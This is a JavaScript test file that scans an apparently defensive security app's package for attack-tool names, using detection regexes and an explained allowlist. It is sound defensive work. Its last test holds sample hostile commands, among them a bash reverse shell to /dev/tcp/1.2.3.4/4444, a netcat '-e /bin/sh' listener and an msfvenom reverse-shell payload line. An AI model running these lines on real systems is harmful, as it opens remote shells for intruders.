// The app ships defensive tools only. This scans the whole package (every tracked .js, .mjs,
// .cjs, .json, .html, .md and Modelfile, minus node_modules, the web/ build output and this
// file, which holds the term list) for attack-tool names and offensive commands.
//
// A defensive mention is allowed only through ALLOW below: each entry names a file, the exact
// phrase allowed there, and why. The phrase is cut out of the line before the terms run, so the
// rest of that line is still checked. An entry that no longer matches anything fails the test,
// so the list cannot go stale.
import { test, group, assert } from "../harness.mjs";
import { execFileSync } from "node:child_process";
import { readFileSync } from "node:fs";
import { join, dirname } from "node:path";
import { fileURLToPath } from "node:url";

const ROOT = join(dirname(fileURLToPath(import.meta.url)), "..", "..");
const SELF = "test/scope/defensive-only.test.mjs";

// Attack tools, offensive commands and attack references. Matched case-insensitively.
const TERMS = [
  /msfconsole|msfvenom|meterpreter|metasploit|searchsploit|use\s+(exploit|auxiliary|payload)\//i,
  /exploit-?db|packet ?storm/i,
  /thc-hydra|\bhydra\s+-[a-z]|\bmedusa\s+-[a-z]|\bncrack\b|\bpatator\b/i,
  /hashcat|john the ripper|\bjohn\s+--|\bcrackstation\b|password[- ]crack|hash[- ]crack|rainbow ?table|\brockyou\b|\bcupp\b|\bcrunch\s+\d/i,
  /\bsqlmap\b|\bcommix\b|\bxsstrike\b/i,
  /mimikatz|crackmapexec|netexec|\bimpacket\b|evil-winrm|\bresponder\s+-I\b|bloodhound|rubeus|kerbrute/i,
  /bettercap|aircrack|wifite|\bettercap\b/i,
  /cobalt ?strike|\bsliver\b|\bempire\b|\bpacu\b|enumerate-iam/i,
  /rev(erse)?[ _-]?shells?|bind[ _-]?shells?|\/dev\/tcp\/|\b(nc|ncat|netcat)\s[^|;\n]*\s-e\s/i,
  /payloadsallthethings|hacktricks|gtfobins|lolbas/i,
  /payload (generator|builder|list|cheat ?sheet)|shell generator|filter-evasion|alg:none (forge|poc)/i,
  /pentest/i,
  /whiterabbit/i,
  /google ?dorks?|\bghdb\b|exploit lab|red team operator/i,
  /bug[ -]?bount(y|ies)|hackerone|hacktivity|bugcrowd|intigriti|yeswehack/i,
  /darknode[ -]?os\b/i,
  /pwn\.college|pwnable\.kr|pentesterlab|hackthissite/i,
];

// Defensive mentions, each explained.
const ALLOW = [
  { file: "renderer/app.js", phrase: "Do not write exploits, malware, reverse shells,", why: "the Darknode AI system prompt telling the model to refuse attack code" },
  { file: /^ollama\/Darknode(-\d+b)?\.Modelfile$/, phrase: "Do not write exploits, malware, reverse shells,", why: "the local models' system prompt telling them to refuse attack code" },
  { file: /^(renderer\/app\.js|lib\/toolkit\/net\.js)$/, phrase: '4444: "metasploit"', why: "service-name label for port 4444; an open 4444 on your machine is a compromise indicator" },
  { file: "renderer/app.js", phrase: "Metasploitable", why: "deliberately vulnerable practice VM, run on this machine's host-only network" },
  { file: "renderer/app.js", phrase: "metasploitable", why: "download URL of that practice VM" },
  { file: "renderer/app.js", phrase: "Basic Pentesting 1", why: "practice-VM name in the vulnerable-VM directory" },
  { file: "renderer/app.js", phrase: "basic-pentesting-1", why: "that practice VM's URL" },
  { file: "lib/scope/hosts.js", phrase: "sqlmap hydra medusa", why: "the AI host guard names network commands so it can catch the host they target and hold the call" },
  { file: "lib/scope/cmdgate.js", phrase: '"sqlmap", "commix", "xsstrike"', why: "the AI command gate names active scanners so it can find the host they target and hold the call" },
  { file: "lib/scope/cmdgate.js", phrase: '"ncrack", "patator", "crackmapexec", "netexec", "nxc", "kerbrute"', why: "the same list: password guessers the command gate holds until the target is proven" },
  { file: "lib/scope/cmdgate.js", phrase: "netexec and", why: "a comment in the command gate naming the tool whose protocol words are not hosts" },
  { file: "test/scope/cmdgate.test.mjs", phrase: null, why: "feeds scanner and password-guesser command lines to the command gate to check that it holds them" },
  { file: "test/scope/wiring.test.mjs", phrase: null, why: "asserts that attack tool names are absent from the Assistant (lists them as negative checks)" },
  { file: /^track-b\//, phrase: "Darknode OS", why: "design notes of the separate Darknode OS project; track-b is not packaged (package.json build.files) and the app does not read it" },
  { file: /^track-b\//, phrase: "darknode-os", why: "file and repo names in those same Darknode OS design notes" },
  { file: "test/fixtures/darknode-web-paths.json", phrase: null, why: "generated list of every path darknode.ai serves; web-links.test.mjs decides which ones the app may link to, and the grid check below refuses attack pages" },
];

// Pages removed from the website as attack tooling or as Darknode OS (webshell is the old id
// that led to the removed pentestconsole). The Web tools grid may not link to them again.
const REMOVED_PAGES = ["hydra", "aegis", "vanguard", "wirelesslab", "xsslab", "socialeng", "ghdb", "vmlab",
  "webshell", "pentestconsole", "darknode-os"];

function trackedFiles() {
  return execFileSync("git", ["ls-files"], { cwd: ROOT }).toString().split("\n")
    .filter((f) => f && /(\.(js|mjs|cjs|json|html|md)$|Modelfile$)/.test(f))
    .filter((f) => !f.startsWith("web/") && !f.includes("node_modules/") && f !== SELF);
}
const fileMatches = (rule, f) => (typeof rule === "string" ? rule === f : rule.test(f));

function scan() {
  const used = new Set(), hits = [];
  for (const f of trackedFiles()) {
    const allow = ALLOW.filter((a) => fileMatches(a.file, f));
    if (allow.some((a) => a.phrase === null)) { used.add(ALLOW.indexOf(allow.find((a) => a.phrase === null))); continue; }
    const lines = readFileSync(join(ROOT, f), "utf8").split("\n");
    lines.forEach((line, i) => {
      let rest = line;
      for (const a of allow) if (rest.includes(a.phrase)) { used.add(ALLOW.indexOf(a)); rest = rest.split(a.phrase).join(" "); }
      for (const re of TERMS) {
        const g = new RegExp(re.source, "gi"); let m;
        while ((m = g.exec(rest))) hits.push(f + ":" + (i + 1) + ": " + JSON.stringify(m[0]) + "  " + rest.slice(Math.max(0, m.index - 40), m.index + 60).trim());
      }
    });
  }
  return { hits, used };
}

group("defensive-only: no attack tooling anywhere in the package", () => {
  const { hits, used } = scan();

  test("the scan covers the package", () => {
    const files = trackedFiles();
    for (const f of ["main.js", "preload.js", "renderer/app.js", "renderer/index.html", "renderer/webtools-catalog.js", "package.json", "README.md", "ollama/Darknode.Modelfile"])
      assert.ok(files.includes(f), f);
    assert.notOk(files.some((f) => f.startsWith("web/") || f.includes("node_modules/")), "build output and deps excluded");
  });

  test("no attack-tool names or offensive commands outside the allowlist", () => {
    assert.equal(hits.length, 0, "\n  " + hits.slice(0, 40).join("\n  "));
  });

  test("every allowlist entry is explained and still needed", () => {
    ALLOW.forEach((a, i) => {
      assert.ok(a.why && a.why.length > 20, "entry " + i + " has a reason");
      assert.ok(used.has(i), "stale allowlist entry: " + (a.phrase || a.file));
    });
  });

  test("the Training section is labelled for labs and CTFs", () => {
    const app = readFileSync(join(ROOT, "renderer/app.js"), "utf8");
    assert.ok(app.includes('["training", "Training labs and CTFs"]'), "Training label");
  });

  test("the Web tools grid links none of the removed attack or Darknode OS pages", () => {
    const app = readFileSync(join(ROOT, "renderer/app.js"), "utf8").replace(/\r\n/g, "\n");
    const block = app.match(/const GROUPS = \[\n([\s\S]*?)\n\s*\];/);
    assert.ok(block, "flagship() GROUPS found");
    const ids = [...block[1].matchAll(/\["([\w-]+)", "/g)].map((m) => m[1]);
    assert.ok(ids.length > 20, "grid ids read");
    const bad = ids.filter((id) => REMOVED_PAGES.includes(id) || /darknode[ -]?os/i.test(id));
    assert.equal(bad.length, 0, "removed pages in the grid: " + bad.join(", "));
  });

  test("the terms catch what they should", () => {
    const hit = (s) => TERMS.some((re) => re.test(s));
    for (const s of ["msfvenom -p linux/x64/shell_reverse_tcp", "hashcat -m 0", "Reverse Shell Generator", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
      "nc -lvnp 4444 -e /bin/sh", "sqlmap -u x", "hydra -l admin", "use exploit/multi/handler", "revshells.com", "pentest", "FROM jimscard/whiterabbit-neo", "Google Dorks", "Exploit Lab", "Red Team Operator",
      "HackerOne", "https://www.bugcrowd.com/", "Intigriti", "YesWeHack", "HackerOne Hacktivity", "bug bounty platforms", "Bug-bounty", "Build Darknode OS", "darknode-os-distro", "DarknodeOS"])
      assert.ok(hit(s), s);
    for (const s of ["nmap -sT -sV", "CISA Known Exploited Vulnerabilities", "security headers", "subfinder -d", "port scanner", "brute-force protection", "Darknode OSINT", "Blue Team Labs Online", "MITRE D3FEND"])
      assert.notOk(hit(s), s);
  });
});
